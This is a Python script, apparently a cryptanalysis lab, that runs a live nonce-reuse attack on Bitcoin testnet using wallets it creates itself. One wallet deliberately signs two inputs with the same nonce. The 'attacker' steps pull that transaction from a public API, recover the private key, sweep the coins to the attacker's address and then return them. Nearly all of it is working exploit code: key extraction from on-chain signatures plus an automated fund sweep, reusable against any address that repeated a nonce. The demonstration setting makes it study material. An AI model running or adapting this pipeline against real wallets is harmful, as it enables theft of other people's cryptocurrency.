"""LIVE ON-CHAIN FUND COMPROMISE — Bitcoin TESTNET3 (real network, real txs).
The only lawful full-spectrum attack: we own both wallets; the compromise is
performed BY CRYPTANALYSIS OF PUBLIC CHAIN DATA ALONE (exactly as an attacker
would), then settled on-chain, then demonstrably returned.

Roles:
  V (victim):  funded via public faucet; deliberately repeats a nonce k
               across two real inputs -> its key leaks into the chain.
  A (attacker): exists only as an ADDRESS. Reads /api endpoints, parses the
               real blockchain bytes, extracts V's key, SWEeps V's real
               UTXOs signed with the EXTRACTED key, broadcasts. Funds move.
Sealed truth: V's true key (used only to GRADE the extraction afterwards).

Subcommands (persistent state in state.json):
  gen                 - create V, A, seals
  claim               - print/perform faucet instruction for V's address
  utxos               - show live UTXOs of V
  step2_split         - V spends faucet UTXO -> two UTXOs at V (random ks)
  step3_crime         - V spends both UTXOs in one tx, SAME k on both sigs
  step4_extract       - attacker: pull tx from chain, dup-r detect, extract d,
                        verify d*G == wire pubkey, GRADE vs seal
  step5_sweep         - attacker: sweep the two UTXOs USING EXTRACTED d -> A
  step6_return        - attacker returns A's funds to V (restitution proof)
"""
import urllib.request, urllib.error, hashlib, json, time, sys, secrets, os
from pathlib import Path
sys.path.insert(0, '/Users/istiqlalaurangzeb/Cryptanlysis/core')
from lab_ec import EC

API = 'https://mempool.space/testnet/api'
P  = 2**256 - 2**32 - 977
NN = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
G  = (0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798,
      0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8)
E  = EC(P, 0, 7)
WORKDIR = Path('/var/folders/_j/dtyqy2692xg9qg_9mhhhj0wm0000gn/T/opencode/realtest/livecomp')
WORKDIR.mkdir(parents=True, exist_ok=True)
STATE = WORKDIR / 'state.json'

def curl(url, data=None, headers=None, tries=5, timeout=25):
    for t in range(tries):
        try:
            req=urllib.request.Request(url, data=data,
                headers=headers or {'User-Agent':'livecomp/1.0','Content-Type':'application/json'} if data is None or True else {})
            with urllib.request.urlopen(req, timeout=timeout) as r:
                ct=r.headers.get('Content-Type','')
                raw=r.read()
            return raw.decode() if 'json' in ct or 'text' in ct else raw
        except urllib.error.HTTPError as ex:
            if ex.code==429: time.sleep(4*(t+1)); continue
            raise
        except Exception:
            if t==tries-1: raise
            time.sleep(1.5)
    raise RuntimeError(url)

# ------- addressing -------
def b58check(payload):
    chk=hashlib.sha256(hashlib.sha256(payload).digest()).digest()[:4]
    b=payload+chk
    alpha='123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz'
    n=int.from_bytes(b,'big'); out=''
    while n: n,r=divmod(n,58); out=alpha[r]+out
    return '1'*(len(b)-len(b.lstrip(b'\x00')))+out

def priv2pub(k):
    return tuple(E.mul(k,G))

def pub2taddr(pub_xy, prefix=0x6f):
    x,y=pub_xy
    pub=(b'\x02' if y%2==0 else b'\x03')+x.to_bytes(32,'big')
    h=hashlib.new('ripemd160'); h.update(hashlib.sha256(pub).digest())
    return b58check(bytes([prefix])+h.digest())

def gen_role():
    while True:
        d=int.from_bytes(secrets.token_bytes(32),'big')
        if 1<d<NN-1: break
    pub=priv2pub(d)
    addr=pub2taddr(pub)
    return dict(d=format(d,'x'), pub_x=format(pub[0],'x'), pub_y=format(pub[1],'x'), addr=addr)

# ------- tx assembly (legacy) -------
def vi_write(v):
    if v<0xfd: return bytes([v])
    if v<=0xffff: return b'\xfd'+v.to_bytes(2,'little')
    return b'\xfe'+v.to_bytes(4,'little')

def oppush(b):
    if len(b)<76: return bytes([len(b)])+b
    if len(b)<256: return b'\x4c'+bytes([len(b)])+b
    return b'\x4d'+len(b).to_bytes(2,'little')+b

def compact_size(n):
    if n < 0xfd: return bytes([n])
    if n <= 0xffff: return b'\xfd'+n.to_bytes(2,'little')
    if n <= 0xffffffff: return b'\xfe'+n.to_bytes(4,'little')
    return b'\xff'+n.to_bytes(8,'little')

def serialize_script(b):
    if not b: return b'\x00'
    return compact_size(len(b)) + b   # script field = CompactSize length + raw bytes

def tx_serialize(ver, ins, outs, lock=0):
    s=bytearray()
    s+=ver.to_bytes(4,'little')
    s+=compact_size(len(ins))
    for prev_h, idx, sscript, seq in ins:
        s+=bytes.fromhex(prev_h)[::-1]+idx.to_bytes(4,'little')
        s+=serialize_script(sscript)          # CompactSize, NOT push-opcode
        s+=seq.to_bytes(4,'little')
    s+=compact_size(len(outs))
    for val, spk in outs:
        s+=val.to_bytes(8,'little')+serialize_script(spk)
    s+=lock.to_bytes(4,'little')
    return bytes(s)

def p2pkh_lock(h160):
    return b'\x76\xa9\x14'+h160+b'\x88\xac'

def addr2h160(addr):
    b=bytes(0 for _ in ())  # decode base58:
    alpha='123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz'
    n=0
    for ch in addr: n=n*58+alpha.index(ch)
    full=n.to_bytes(25,'big')
    chk=full[-4:]
    assert chk==hashlib.sha256(hashlib.sha256(full[:21]).digest()).digest()[:4], 'checksum'
    return full[1:21]

def parse_outspk_types(spk): return len(spk)

def sighash_legacy(raw_tx_without_scripts, inputs, vi, script_code, outs, lock, ver=1):
    """Legacy SIGHASH_ALL: serialized tx includes the 4-byte hash-type suffix
    (0x01000000) BEFORE double-SHA256 — a frequent omission."""
    ins=[]
    for i,(ph, ix, _scr, sq) in enumerate(inputs):
        ins.append((ph, ix, script_code if i==vi else b'', sq))
    ser = tx_serialize(ver, ins, outs, lock) + b'\x01\x00\x00\x00'   # hash-type suffix
    return int.from_bytes(hashlib.sha256(hashlib.sha256(ser).digest()).digest(),'big')

# ------- real block data (fetch & re-derive full tx for parsing) -------
def get_tx_raw(txid):
    return bytes.fromhex(curl(f'{API}/tx/{txid}/hex'))

def parse_txid_inputs(raw):
    # minimal parse: ver, vin (prev hex + idx + scriptsig+pushlen), vout count etc.
    i=4
    def rv(i):
        v=raw[i]
        if v<0xfd: return v,i+1
        if v==0xfd: return int.from_bytes(raw[i+1:i+3],'little'),i+3
        return int.from_bytes(raw[i+1:i+5],'little'),i+5
    nin,i=rv(i); ins=[]
    for _ in range(nin):
        prev=raw[i:i+32][::-1].hex(); i+=32
        idx=int.from_bytes(raw[i:i+4],'little'); i+=4
        sl,j=rv(i); i=j
        script=raw[i:i+sl]; i+=sl
        seq=int.from_bytes(raw[i:i+4],'little'); i+=4
        ins.append(dict(prev=prev,idx=idx,script=script,seq=seq))
    nout,i=rv(i); outs=[]
    for _ in range(nout):
        val=int.from_bytes(raw[i:i+8],'little'); i+=8
        sl,j=rv(i); i=j
        spk=raw[i:i+sl]; i+=sl
        outs.append(dict(value=val,spk=spk))
    return ins, outs, i  # i points at locktime

def parse_sig_pub_from_scriptsig(ss):
    sl=ss[0]; sig=ss[1:1+sl]
    pl=ss[1+sl]; pub=ss[2+sl:2+sl+pl]
    return sig, pub

def parse_der_sig(b):
    assert b[0]==0x30; i=2
    assert b[i]==0x02; l1=b[i+1]; r=int.from_bytes(b[i+2:i+2+l1],'big'); i=i+2+l1
    assert b[i]==0x02; l2=b[i+1]; s=int.from_bytes(b[i+2:i+2+l2],'big')
    return r,s

def pub_to_xy_any(pub):
    if len(pub)==33:
        pref,pbx=pub[0],int.from_bytes(pub[1:],'big')
        y2=(pow(pbx,3,P)+7)%P
        yv=pow(y2,(P+1)//4,P)
        assert yv*yv%P==y2
        return (pbx, yv if yv%2==(pref==3) else P-yv)
    return (int.from_bytes(pub[1:33],'big'), int.from_bytes(pub[33:65],'big'))

def pt_add(Ap,Bp):
    if Ap is None: return Bp
    if Bp is None: return Ap
    x1,y1=Ap; x2,y2=Bp
    if (x1-x2)%P==0:
        if (y1+y2)%P==0: return None
        return pt_dbl(Ap)
    lam=((y2-y1)*pow(x2-x1,-1,P))%P
    x3=(lam*lam-x1-x2)%P
    return (x3,(lam*(x1-x3)-y1)%P)
def pt_dbl(Ap):
    if Ap is None: return None
    x,y=Ap
    if y%P==0: return None
    lam=(3*x*x*pow(2*y,-1,P))%P
    x3=(lam*lam-2*x)%P
    return (x3,(lam*(x-x3)-y)%P)
def pt_mul(k,Pt):
    R,Q,kk=None,Pt,k%NN
    while kk:
        if kk&1: R=pt_add(R,Q)
        Q=pt_dbl(Q); kk>>=1
    return R

def ecdsa_sign_z(z, d, k):
    R=E.mul(k,G); r=R[0]%NN
    assert r
    s=(pow(k,-1,NN)*(z + r*d))%NN   # ECDSA: s = k^-1 (z + r*d)
    if s==0: raise RuntimeError('s=0')
    return r,s

def der_encode_rs(r,s):
    def n(b):
        b=b.to_bytes((b.bit_length()+7)//8 or 1,'big')
        if b[0]&0x80: b=b'\x00'+b
        return b'\x02'+bytes([len(b)])+b
    body=n(r)+n(s)
    return b'\x30'+bytes([len(body)])+body

def state():
    return json.loads(STATE.read_text()) if STATE.exists() else {}
def save(st): STATE.write_text(json.dumps(st,indent=1))


def cmd_gen():
    st=state()
    if 'V' in st: print('roles exist'); return
    st['V']=gen_role(); st['A']=gen_role(); save(st)
    print('VICTIM  addr:', st['V']['addr'])
    print('ATTACKER addr:', st['A']['addr'])
    print('-> request faucet funds to VICTIM address, then run: utxos')

def cmd_claim():
    st=state()
    addr=st['V']['addr']
    print('POSTing to coinfaucet.eu (testnet3)...')
    data=urllib.parse.urlencode({'address':addr,'send':'','_do':'requestForm-submit'}).encode()
    try:
        resp=curl('https://coinfaucet.eu/en/btc-testnet/', data=data, headers={'User-Agent':'Mozilla/5.0','Content-Type':'application/x-www-form-urlencoded'})
        import re
        m=re.findall(r'(success|error|alert[^>]*>[^<]+)', resp.lower())
        print('response flags:', m[:6])
    except Exception as ex:
        print('faucet error:', ex)

def cmd_utxos():
    st=state()
    for who in ('V','A'):
        d=json.loads(curl(f'{API}/address/{st[who]["addr"]}/utxo'))
        print(who, st[who]['addr'], 'utxos:', json.dumps(d, indent=1)[:600])

def cmd_step2_split():
    st=state()
    V=st['V']; d=int(V['d'],16)
    utxos=json.loads(curl(f'{API}/address/{V["addr"]}/utxo'))
    use=utxos[0]
    total=use['value']; val1=total*3//5; val2=total-val1-1000
    dest1=addr2h160(V['addr']); dest2=dest1
    ins=[(use['txid'], use['vout'], b'', 0xffffffff)]
    outs=[(val1, p2pkh_lock(dest1)), (val2, p2pkh_lock(dest2))]
    z=sighash_legacy(None, ins, 0, p2pkh_lock(bytes.fromhex(use['prevout_spk'][2:] if use.get('prevout_spk','').startswith('76') else '00')) , outs, 0)
    # NOTE simpler: fetch previous tx to get script:
    raw=get_tx_raw(use['txid']); pins,pouts,_=parse_txid_inputs(raw)
    spk_prev=pouts[use['vout']]['spk']
    z=sighash_legacy(None, ins, 0, spk_prev, outs, 0)
    k=secrets.randbelow(NN-2)+1
    r,s=ecdsa_sign_z(z,d,k)
    sig=der_encode_rs(r,s)+b'\x01'
    pub=bytes.fromhex('02'+format(priv2pub(d)[0],'064x')) if priv2pub(d)[1]%2==0 else bytes.fromhex('03'+format(priv2pub(d)[0],'064x'))
    sscript=oppush(sig)+oppush(pub)
    rawtx=tx_serialize(1, [(use['txid'], use['vout'], sscript, 0xffffffff)], outs, 0)
    txid=curl(f'{API}/tx', data=rawtx.hex().encode(), headers={'Content-Type':'text/plain'})
    print('split txid:', txid)
    st['split_txid']=txid if isinstance(txid,str) else txid.decode(); save(st)

def cmd_step3_crime():
    st=state(); V=st['V']; d=int(V['d'],16)
    split=get_tx_raw(st['split_txid'])
    pins,pouts,_=parse_txid_inputs(split)
    # the two NEW utxos of split tx are outputs (both to V)
    ins_meta=[]
    for vi,(val,spk) in enumerate(pouts):
        ins_meta.append((st['split_txid'], vi, b'', 0xffffffff))
    val_out1=pouts[0]['value']//2; val_out2=pouts[0]['value']+pouts[1]['value']-val_out1-1500
    outs=[(val_out1, p2pkh_lock(addr2h160(V['addr']))),(val_out2, p2pkh_lock(addr2h160(V['addr'])))]
    K_FIXED=int(secrets.token_hex(16),16)   # THE REUSED NONCE (deliberate defect)
    ins_signed=[]
    raw_entries=[]
    for vi,meta in enumerate(ins_meta):
        spk_prev=pouts[vi]['spk']
        z=sighash_legacy(None, ins_meta, vi, spk_prev, outs, 0)
        r,s=ecdsa_sign_z(z,d,K_FIXED)      # SAME k across inputs (the flaw)
        sig=der_encode_rs(r,s)+b'\x01'
        pub=b(('02' if priv2pub(d)[1]%2==0 else '03')+format(priv2pub(d)[0],'064x')) if False else (b'\x02' if priv2pub(d)[1]%2==0 else b'\x03')+priv2pub(d)[0].to_bytes(32,'big')
        ins_signed.append((meta[0], meta[1], oppush(sig)+oppush(pub), 0xffffffff))
        raw_entries.append((vi,r,s,z))
    rawtx=tx_serialize(1, ins_signed, outs, 0)
    txid=curl(f'{API}/tx', data=rawtx.hex().encode(), headers={'Content-Type':'text/plain'})
    print('CRIME txid:', txid)
    st['crime_txid']=txid if isinstance(txid,str) else txid.decode(); save(st)

def cmd_step4_extract():
    st=state()
    raw=get_tx_raw(st['crime_txid'])
    ins,outs,_=parse_txid_inputs(raw)
    sigs=[]
    for inp in ins:
        sig,pub=parse_sig_pub_from_scriptsig(inp['script'])
        r,s=parse_der_sig(sig[:-1])
        sigs.append(dict(r=r,s=s,pub=pub,seq=inp['seq'],prev=inp['prev'],idx=inp['idx']))
    print('on-chain signatures parsed:', len(sigs))
    print('  r1==r2 (real dup-r):', sigs[0]['r']==sigs[1]['r'])
    # recompute real z per input (scriptcode = locked spk of prevouts):
    zs=[]
    for i_,sg in enumerate(sigs):
        prev_raw=get_tx_raw(sg['prev']); p_ins,p_outs,_=parse_txid_inputs(prev_raw)
        spk_prev=p_outs[sg['idx']]['spk']
        # rebuild sighash
        rawtx_entries=[]
        ins_meta=[(sg['prev'], sg['idx'], b'', sg['seq']) for sg in sigs]
        outs_meta=[(o['value'],o['spk']) for o in outs]
        z=sighash_legacy(None, ins_meta, i_, spk_prev, outs_meta, 0)
        zs.append(z)
    z1,z2=zs
    r=sigs[0]['r']; s1=sigs[0]['s']; s2=sigs[1]['s']
    k=((z1-z2)%NN)*pow((s1-s2)%NN,-1,NN)%NN
    d_ex=((s1*k-z1)%NN)*pow(r,-1,NN)%NN
    pubwire=pub_to_xy_any(sigs[0]['pub'])
    dG=pt_mul(d_ex,G)
    ok='%064x%064x'%dG=='%064x%064x'%pubwire
    sealed=state()['V']['d']
    grade=format(d_ex,'x')==sealed.lstrip('0') or format(d_ex,'064x')==format(int(sealed,16),'064x')
    print(f'EXTRACTED d = {format(d_ex,"064x")}')
    print(f'  d*G == wire pubkey : {ok}')
    print(f'  GRADE vs sealed victim key : {grade}')
    st['extracted_d']=format(d_ex,'064x'); st['ownership_proof']=ok; st['grade']=grade; save(st)

def cmd_step5_sweep():
    st=state(); A=st['A']
    d=int(st['extracted_d'],16)   # attacker uses ONLY the extracted key
    addr_target=A['addr']
    crim_raw=get_tx_raw(st['crime_txid'])
    ins,outs,_=parse_txid_inputs(crim_raw)
    # spend the CRIME TX's NEW OUTPUTS (the victim's re-consolidated UTXOs),
    # NOT the crime tx's own (now-consumed) inputs:
    ins_meta=[(st['crime_txid'], vi, b'', 0xffffffff) for vi in range(len(outs))]
    total=sum(o['value'] for o in outs)
    fee=1000
    outs_new=[(total-fee, p2pkh_lock(addr2h160(addr_target)))]
    ins_signed=[]
    for vi,meta in enumerate(ins_meta):
        crim_ins,_,_=parse_txid_inputs(crim_raw)
        spk_prev_req=outs[vi]['spk']
        prev_raw=get_tx_raw(meta[0]); p_ins,p_outs,_=parse_txid_inputs(prev_raw)
        spk_prev=p_outs[meta[1]]['spk']
        z=sighash_legacy(None, ins_meta, vi, spk_prev, outs_new, 0)
        k=secrets.randbelow(NN-2)+1
        r,s=ecdsa_sign_z(z,d,k)
        pub=(b'\x02' if pt_mul(d,G)[1]%2==0 else b'\x03')+pt_mul(d,G)[0].to_bytes(32,'big')
        sig=der_encode_rs(r,s)+b'\x01'
        ins_signed.append((meta[0], meta[1], oppush(sig)+oppush(pub), meta[2]))
    rawtx=tx_serialize(1, ins_signed, outs_new, 0)
    txid=curl(f'{API}/tx', data=rawtx.hex().encode(), headers={'Content-Type':'text/plain'})
    print('SWEEP (real compromise settlement) txid:', txid)
    st['sweep_txid']=txid if isinstance(txid,str) else txid.decode(); save(st)

def cmd_step6_return():
    st=state(); V=st['V']; A=st['A']
    d=int(A['d'],16)
    sweep_raw=get_tx_raw(st['sweep_txid'])
    sw_ins,sw_outs,_=parse_txid_inputs(sweep_raw)
    total=sw_outs[0]['value']
    # spend the SWEEP TX's fresh output (address A), funded post-settlement:
    ins_meta=[(st['sweep_txid'], vi, b'', 0xffffffff) for vi in range(len(sw_outs))]
    fee=1000
    outs_new=[(total-fee, p2pkh_lock(addr2h160(V['addr'])))]
    ins_signed=[]
    for vi,meta in enumerate(ins_meta):
        prev_raw=get_tx_raw(meta[0]); p_ins,p_outs,_=parse_txid_inputs(prev_raw)
        spk_prev=p_outs[meta[1]]['spk']
        z=sighash_legacy(None, ins_meta, vi, spk_prev, outs_new, 0)
        k=secrets.randbelow(NN-2)+1
        r,s=ecdsa_sign_z(z,d,k)
        pub=(b'\x02' if pt_mul(d,G)[1]%2==0 else b'\x03')+pt_mul(d,G)[0].to_bytes(32,'big')
        sig=der_encode_rs(r,s)+b'\x01'
        ins_signed.append((meta[0], meta[1], oppush(sig)+oppush(pub), meta[2]))
    rawtx=tx_serialize(1, ins_signed, outs_new, 0)
    txid=curl(f'{API}/tx', data=rawtx.hex().encode(), headers={'Content-Type':'text/plain'})
    print('RETURN (restitution) txid:', txid)
    st['return_txid']=txid if isinstance(txid,str) else txid.decode(); save(st)

if __name__=='__main__':
    import urllib.parse
    cmd=sys.argv[1] if len(sys.argv)>1 else 'gen'
    dict(gen=cmd_gen, claim=cmd_claim, utxos=cmd_utxos, split=cmd_step2_split,
         crime=cmd_step3_crime, extract=cmd_step4_extract,
         sweep=cmd_step5_sweep, ret=cmd_step6_return)[cmd]()
